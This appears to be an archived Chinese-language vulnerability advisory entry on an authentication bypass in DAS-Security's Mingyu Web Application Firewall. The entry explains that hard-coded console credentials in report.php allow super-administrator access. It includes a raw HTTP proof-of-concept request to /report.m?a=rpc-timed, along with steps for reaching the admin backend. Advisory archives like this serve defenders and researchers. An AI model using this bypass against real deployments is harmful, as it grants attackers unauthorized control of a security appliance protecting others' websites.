---
title: 安恒明御 Web 防火墙(WAF) 前台绕过
cve: ''
severity: 高危
type: 认证绕过/未认证
vendor: 安恒
product: 安恒明御Web防火墙
published: '2022-07-25'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2022-3786.html
biupoc_url: https://poc.biu.life/ti/iHgXlD7suC6-O8YswzQFD6iojdQOwdqs3MtM7nyi-jH6YxJfqaDmbAmarJR5-psGJnaZsYzkx-H9HV_C0Z8jbZzplbCnDYU
references:
- https://www.ddpoc.com/DVB-2022-3786.html
---

# 安恒明御 Web 防火墙(WAF) 前台绕过

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iHgXlD7suC6-O8YswzQFD6iojdQOwdqs3MtM7nyi-jH6YxJfqaDmbAmarJR5-psGJnaZsYzkx-H9HV_C0Z8jbZzplbCnDYU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：认证绕过/未认证
- **影响产品**：安恒明御Web防火墙
- **收录日期**：2022-07-25
- **PoC 状态**：Public

## 描述

明御Web应用防火墙（简称：WAF）是一款专注为网站、APP等Web业务系统提供安全防护的专业应用安全防护产品，对网站及APP业务流量进行多维度、深层次的安全检测和防护；采用深度机器学习及威胁情报技术，通过主动安全与被动安全相结合方式识别可疑、已知、未知安全威胁，有效保障网站及APP业务安全可靠运行。漏洞由于在 report.php 中硬编码了 console登录信息，导致可以直接通过 URL 登录后台并获得 console 超级管理员权限。 首先可通过/report.m?a=rpc-timed端点判断是否存在漏洞，如部分老版本未修复则直接返回200状态码，显示 error 等错误则代表该漏洞存在。删除后面等URL参数后直接访问跟目录即可进入管理后台

## PoC

```http
GET /report.m?a=rpc-timed HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux i686 on x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/53.0.2820.59 Safari/537.36
```

独立文件：[`pocs/2022/2022_安恒明御-web-防火墙-waf-前台绕过.http`](../../pocs/2022/2022_安恒明御-web-防火墙-waf-前台绕过.http)


## 参考链接

- https://www.ddpoc.com/DVB-2022-3786.html
